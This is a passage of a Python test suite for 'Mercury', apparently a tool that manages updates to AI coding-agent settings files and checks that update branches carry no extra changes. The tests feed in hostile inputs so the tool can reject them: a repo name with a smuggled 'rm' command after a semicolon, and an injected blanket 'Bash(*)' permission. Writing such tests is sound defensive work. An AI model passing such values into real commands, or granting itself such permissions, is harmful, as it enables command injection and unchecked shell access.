                self.assertIn(rel, git(self.bare, "ls-tree", "-r", "--name-only", new))  # the alias really is in the commit
                self.gh.all_green(new)
                rc, out, err = self.merge()
                self.assertEqual(rc, 1, out + err)
                self.assertIn(f"{rel}: belongs to the project area", err)
                self.assertEqual(self.gh.named("pr", "merge"), [])

    def checkout(self, sha):
        git(self.target, "fetch", "-q", "origin", f"+refs/heads/*:refs/remotes/origin/*")
        git(self.target, "switch", "-q", "--detach", sha)
        return True


class Verify(Fixture):
    def run_verify(self, head_ref):
        return self.run_tool("verify", "--head-ref", head_ref)

    def settings_release(self):
        path = self.m / "packs/extra/pack.json"
        spec = json.loads(path.read_bytes())
        spec["settings"] = json.loads((ROOT / "packs/superpowers/pack.json").read_bytes())["settings"]
        write(path, json.dumps(spec))
        new = self.m_commit(2)
        self.release(new)
        return new

    def test_an_update_may_carry_the_declared_settings(self):
        write(self.target / ".claude/settings.json", '{"env":{"KEEP":"mine"}}')
        git(self.target, "add", ".claude/settings.json")
        git(self.target, "commit", "-qm", "project settings")
        git(self.target, "push", "-q", "origin", BASE)
        branch, head, _ = self.published(self.settings_release())
        git(self.target, "switch", "-q", "--detach", head)
        rc, out, err = self.run_verify(branch)
        self.assertEqual(rc, 0, out + err)
        changed = git(self.target, "diff", "--name-only", f"origin/{BASE}", head).splitlines()
        for rel in (".claude/settings.json", ".codex/config.toml", ".pi/settings.json", ".gitignore"):
            self.assertIn(rel, changed)
        self.assertEqual(json.loads((self.target / ".claude/settings.json").read_bytes())["env"]["KEEP"], "mine")

    def test_extra_changes_in_settings_files_are_refused(self):
        branch, head, _ = self.published(self.settings_release())
        # Set the mode in the index on every OS. Do not treat the unchanged file on disk as a local edit.
        git(self.target, "config", "core.filemode", "false")
        for rel, extra in [(".codex/config.toml", "\n[agents]\nother=true\n"),
                           (".claude/settings.json", "permissions"), (".gitignore", "private/\n"),
                           (".pi/settings.json", "executable"), (".gitignore", "deleted")]:
            with self.subTest(rel=rel, extra=extra):
                git(self.target, "switch", "-q", "--detach", head)
                path = self.target / rel
                if extra == "executable":
                    git(self.target, "update-index", "--chmod=+x", rel)
                else:
                    if extra == "permissions":
                        data = json.loads(path.read_bytes())
                        data["permissions"] = {"allow": ["Bash(*)"]}
                        write(path, json.dumps(data))
                    elif extra == "deleted":
                        path.unlink()
                    else:
                        write(path, path.read_bytes() + extra.encode())
                    git(self.target, "add", rel)
                git(self.target, "commit", "-qm", "unrelated change")
                if extra == "executable":
                    self.assertEqual(git(self.target, "ls-tree", "HEAD", "--", rel).split()[0], "100755")
                rc, out, err = self.run_verify(branch)
                self.assertEqual(rc, 1, out + err)
                self.assertIn(rel, err)

    def test_a_lock_that_misstates_settings_is_refused(self):
        branch, head, _ = self.published(self.settings_release())
        git(self.target, "switch", "-q", "--detach", head)
        lock = json.loads((self.target / LOCK).read_bytes())
        bad = json.loads((self.target / LOCK).read_bytes())
        bad["settings"]["files"][".claude/settings.json"][0]["value"]["source"]["ref"] = "a" * 40
        U.inst.parse_settings_lock(bad)  # valid shape, but not what the release declared
        write(self.target / LOCK, json.dumps(bad))
        git(self.target, "add", LOCK)
        git(self.target, "commit", "-qm", "different marketplace pin")
        rc, out, err = self.run_verify(branch)
        self.assertEqual(rc, 1, out + err)
        self.assertIn("settings", err)
        lock["settings"]["created"] = []
        write(self.target / LOCK, json.dumps(lock))
        git(self.target, "add", LOCK)
        git(self.target, "commit", "-qm", "wrong settings ownership")
        rc, out, err = self.run_verify(branch)
        self.assertEqual(rc, 1, out + err)
        self.assertIn("settings", err)
        lock["settings"]["files"][".claude/settings.json"][0]["path"] = ["env", "OTHER"]
        with self.assertRaisesRegex(U.Stop, "settings|setting"):
            U.lock_of(json.dumps(lock).encode(), "old lock")

    def test_an_update_never_creates_a_settings_file_the_project_ignored(self):
        write(self.target / ".gitignore", ".claude/*\n")
        git(self.target, "add", ".gitignore")
        git(self.target, "commit", "-qm", "private Claude config")
        git(self.target, "push", "-q", "origin", BASE)
        self.settings_release()
        rc, out, err = self.publish()
        self.assertEqual(rc, 1, out + err)
        self.assertIn(".claude/settings.json", err)
        self.assertIn("locally", err)
        self.assertEqual(self.remote_branches(), [BASE])
        self.assertEqual(self.gh.prs, [])

    def test_an_ordinary_branch_is_not_verified_here(self):
        rc, out, err = self.run_verify("feature/x")
        self.assertEqual((rc, "nothing to verify" in out), (0, True))

    def test_a_good_update_head_passes(self):
        branch, head, pr = self.published()
        git(self.target, "switch", "-q", "--detach", head)
        rc, out, err = self.run_verify(branch)
        self.assertEqual(rc, 0, out + err)

    def test_verify_makes_no_github_call_and_writes_nothing(self):
        branch, head, pr = self.published()
        git(self.target, "switch", "-q", "--detach", head)
        before = git(self.target, "status", "--porcelain=v1", "--ignored")
        self.gh.calls.clear()
        self.assertEqual(self.run_verify(branch)[0], 0)
        self.assertEqual((self.gh.calls, git(self.target, "status", "--porcelain=v1", "--ignored")), ([], before))

    def test_a_bad_update_head_fails(self):
        branch, head, pr = self.published()
        new = self.edit_branch(branch, {"src/app.py": "x\n"})
        git(self.target, "fetch", "-q", "origin", branch)
        git(self.target, "switch", "-q", "--detach", new)
        rc, out, err = self.run_verify(branch)
        self.assertEqual(rc, 1, out + err)
        self.assertIn("src/app.py: not a Mercury-managed path", err)

    def test_an_update_branch_name_of_the_wrong_shape_fails(self):
        rc, out, err = self.run_verify("mercury/update-zzz")
        self.assertEqual(rc, 1, out + err)


class CommandLine(unittest.TestCase):
    def run_cli(self, *args):
        r = subprocess.run([sys.executable, "-B", str(TOOL), *args], capture_output=True, text=True, encoding="utf-8")
        return r.returncode, r.stdout + r.stderr

    # The argument lists the released workflows use. An older copy of the managed workflow may call the newest tool, so these
    # must keep parsing, and no subcommand may ever require an option that is not on this list.
    RELEASED = {
        "publish": ["--target", "--mercury", "--repo", "--base"],
        "merge": ["--target", "--mercury", "--repo", "--base"],  # --required-checks-json is optional
        "verify": ["--target", "--mercury", "--base", "--head-ref"],
    }

    def test_released_command_lines_still_parse_and_no_new_option_is_required(self):
        ap = U.build_parser()
        choices = ap._subparsers._group_actions[0].choices
        self.assertEqual(set(choices), set(self.RELEASED))
        for name, sub in choices.items():
            required = sorted(o for a in sub._actions if a.required for o in a.option_strings[:1])
            self.assertEqual(required, sorted(self.RELEASED[name]), f"{name}: the set of required options changed")
        for argv in (["publish", "--target", "t", "--mercury", "m", "--repo", "o/r", "--base", "develop"],
                     ["merge", "--target", "t", "--mercury", "m", "--repo", "o/r", "--base", "develop"],
                     ["merge", "--target", "t", "--mercury", "m", "--repo", "o/r", "--base", "develop", "--required-checks-json", "[]"],
                     ["verify", "--target", "t", "--mercury", "m", "--base", "develop", "--head-ref", "x"]):
            ap.parse_args(argv)

    def test_usage_errors_exit_2(self):
        self.assertEqual(self.run_cli()[0], 2)
        self.assertEqual(self.run_cli("publish")[0], 2)
        self.assertEqual(self.run_cli("merge", "--target", "x", "--mercury", "y", "--base", "main")[0], 2)  # no --repo
        self.assertEqual(self.run_cli("nonsense")[0], 2)

    def test_a_bad_repo_or_branch_or_directory_is_a_safety_error(self):
        tmp = tempfile.mkdtemp()
        self.addCleanup(lambda: os.rmdir(tmp))
        for repo in ("nope", "a/b/c", "a/b;rm", "-x/y", "a b/c"):
            with self.subTest(repo=repo):
                rc, out = self.run_cli("merge", "--target", tmp, "--mercury", tmp, "--base", "main", f"--repo={repo}")
                self.assertEqual((rc, "owner/name" in out), (2, True))
        for base in ("a..b", "-x", "mercury/update-aaaaaaaaaaaa", "a b"):
            with self.subTest(base=base):
                rc, out = self.run_cli("merge", "--target", tmp, "--mercury", tmp, f"--base={base}", "--repo", REPO)
                self.assertEqual(rc, 2, out)
        rc, out = self.run_cli("merge", "--target", os.path.join(tmp, "missing"), "--mercury", tmp, "--base", "main", "--repo", REPO)
        self.assertEqual(rc, 2, out)


if __name__ == "__main__":
    unittest.main()
